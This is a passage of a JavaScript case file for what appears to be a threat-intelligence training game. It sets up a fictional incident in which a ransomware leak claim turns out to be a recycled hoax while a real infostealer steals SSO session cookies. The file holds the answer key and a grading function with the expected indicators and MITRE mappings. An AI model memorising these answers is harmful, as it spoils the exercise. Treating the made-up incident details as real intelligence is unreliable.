        'Separate noise from reality, bypass sandbox evasion via the Static Decompiler, deploy a Live Monitor via the Timeline pill to catch Day 10 market activity, and submit your full CTI Assessment & BLUF Executive Report.',
      triageMessages: [
        {
          author: 'Marek Novák',
          initials: 'MN',
          role: 'Lead CTI Analyst',
          kind: 'mentor',
          time: 'Day 1 · 08:45',
          body:
            'Triage open for INC-2026-18. Check both emails in Mail Client, verify the VORTEX LOCK leak in Darkweb / TG + MISP Feed + Code / Paste, and do NOT trust the 0/90 Clean VT verdict or stale WHOIS on the MKT-WKSTN-12 endpoint alert. ' +
            'Once all Day 1 leads are uncovered, deploy a Live Monitor via the top-bar Timeline pill to advance to Day 10.'
        }
      ],
      hints: []
    },

    /* ----------------------------------------------------------------------
       7. Evaluation & Optional CTI Assessment (Verdict, Confidence, Diamond, BLUF)
       ---------------------------------------------------------------------- */
    evaluation: {
      recommendedTlp: 'TLP:AMBER',
      ctiAssessment: {
        enabled: true,
        expectedVerdict: 'True Positive',
        expectedConfidence: ['Moderate', 'High'],
        blufPlaceholder:
          'BLUF: Clarify that the 420 GB VORTEX LOCK ransomware claim is a recycled 2022 hoax (no ERP breach), BUT confirm a real quiet infostealer compromise of l.berger (MKT-WKSTN-12) resulting in Day 10 SSO session-cookie theft and replay from 185.220.102.244...'
      },
      fields: [
        {
          key: 'hoaxActor',
          label: 'Debunked Ransomware Hoax Actor',
          hint: 'Recycled 2022 EuroCargo leak (False Positive for ERP breach)',
          placeholder: 'e.g. VORTEX LOCK',
          stixType: 'threat_actor'
        },
        {
          key: 'stealerC2',
          label: 'Real Infostealer C2 Domain or IP',
          hint: 'Drop-caught domain or offshore gate IP',
          placeholder: 'e.g. font-assets-cdn.xyz or 45.142.212.91',
          stixType: 'domain'
        },
        {
          key: 'resellerOrTag',
          label: 'Telegram Stealer Reseller Handle or Build Tag',
          hint: 'Uncovered in Static Decompiler & Day 10 Telegram listing',
          placeholder: 'e.g. @k0b_logs_eu or #REDLINE_MKT_EU26',
          stixType: 'artifact'
        },
        {
          key: 'compromisedAsset',
          label: 'Compromised Employee / Workstation',
          hint: 'Victim whose SSO cookies were harvested',
          placeholder: 'e.g. l.berger or MKT-WKSTN-12',
          stixType: 'host'
        },
        {
          key: 'replayProxyIp',
          label: 'Session-Cookie Replay Proxy IP (Day 10)',
          hint: 'Correlated via Day 10 MISP alert & SSO-IDP-01 logs',
          placeholder: 'e.g. 185.220.102.244',
          stixType: 'ipv4'
        }
      ],
      mitreOptions: [
        { id: 'T1539', name: 'Steal Web Session Cookie', tactic: 'Credential Access', correct: true },
        { id: 'T1550.004', name: 'Use Alternate Authentication Material: Web Session Cookie', tactic: 'Defense Evasion', correct: true },
        { id: 'T1497.001', name: 'Virtualization/Sandbox Evasion: System Checks', tactic: 'Defense Evasion', correct: true },
        { id: 'T1204.002', name: 'User Execution: Malicious File (Trojanized PDF Patch)', tactic: 'Execution', correct: true },
        { id: 'T1486', name: 'Data Encrypted for Impact (Ransomware)', tactic: 'Impact', correct: false, reason: 'The VORTEX LOCK ransomware claim was proven to be a recycled 2022 hoax; no ERP encryption occurred.' },
        { id: 'T1190', name: 'Exploit Public-Facing Application', tactic: 'Initial Access', correct: false, reason: 'Initial access occurred via user execution of a trojanized software crack, not a public exploit.' }
      ],
      evaluate: function (draft, normalize) {
        const items = [];
        const hoax = String(draft.hoaxActor || '').trim().toLowerCase();
        if (hoax.includes('vortex')) {
          items.push({
            label: 'Debunked Ransomware Hoax Actor',
            status: 'pass',
            detail: 'Verified. VORTEX LOCK\'s 420 GB claim was proven to be a recycled 2022 EuroCargo leak.'
          });
        } else {
          items.push({
            label: 'Debunked Ransomware Hoax Actor',
            status: 'miss',
            detail: 'Identify the noisy ransomware actor behind the recycled 2022 leak hoax.'
          });
        }

        const c2 = normalize(draft.stealerC2);
        if (c2 === 'font-assets-cdn.xyz' || c2 === '45.142.212.91') {
          items.push({
            label: 'Real Infostealer C2 Domain or IP',
            status: 'pass',
            detail: 'Verified. Drop-caught domain font-assets-cdn.xyz -> 45.142.212.91 was used to exfiltrate browser cookies.'
          });
        } else {
          items.push({
            label: 'Real Infostealer C2 Domain or IP',
            status: 'miss',
            detail: 'Provide the drop-caught infostealer C2 domain or offshore gate IP discovered via Passive DNS & Static Decompiler.'
          });
        }

        const tag = String(draft.resellerOrTag || '').trim().toLowerCase();
        if (tag.includes('k0b_logs_eu') || tag.includes('redline_mkt_eu26')) {
          items.push({
            label: 'Telegram Stealer Reseller Handle / Build Tag',
            status: 'pass',
            detail: 'Verified. @k0b_logs_eu (#REDLINE_MKT_EU26) linked the MKT-WKSTN-12 sample directly to the Day 10 Telegram sale.'
          });
        } else {
          items.push({
            label: 'Telegram Stealer Reseller Handle / Build Tag',
            status: 'miss',
            detail: 'Recover the Telegram reseller handle or stealer build tag from the Static Decompiler and Day 10 feed.'
          });
        }

        const vic = String(draft.compromisedAsset || '').trim().toLowerCase();
        if (vic.includes('l.berger') || vic.includes('berger') || vic.includes('mkt-wkstn-12')) {
          items.push({
            label: 'Compromised Employee / Workstation',
            status: 'pass',
            detail: 'Verified. l.berger on MKT-WKSTN-12 had active Meridian SSO session cookies stolen.'
          });
        } else {
          items.push({
            label: 'Compromised Employee / Workstation',
            status: 'miss',
            detail: 'Identify the employee or workstation whose browser session cookies were harvested.'
          });
        }

        const proxy = normalize(draft.replayProxyIp);
        if (proxy === '185.220.102.244') {
          items.push({
            label: 'Session-Cookie Replay Proxy IP (Day 10)',
            status: 'pass',
            detail: 'Verified. 185.220.102.244 replayed l.berger\'s stolen MS_SSO_SID cookie on Day 10.'
          });
        } else {
          items.push({
            label: 'Session-Cookie Replay Proxy IP (Day 10)',
            status: 'miss',
            detail: 'Advance to Day 10 via the Timeline & Live Monitor panel to capture the cookie-replay proxy IP.'
          });
        }

        return items;
      }
    }
  };

  CTIOS.data = CTIOS.data || {};
  CTIOS.data.case18 = case18Data;
  if (typeof CTIOS.registerCase === 'function') {
    CTIOS.registerCase(case18Data);
  }
})(window);
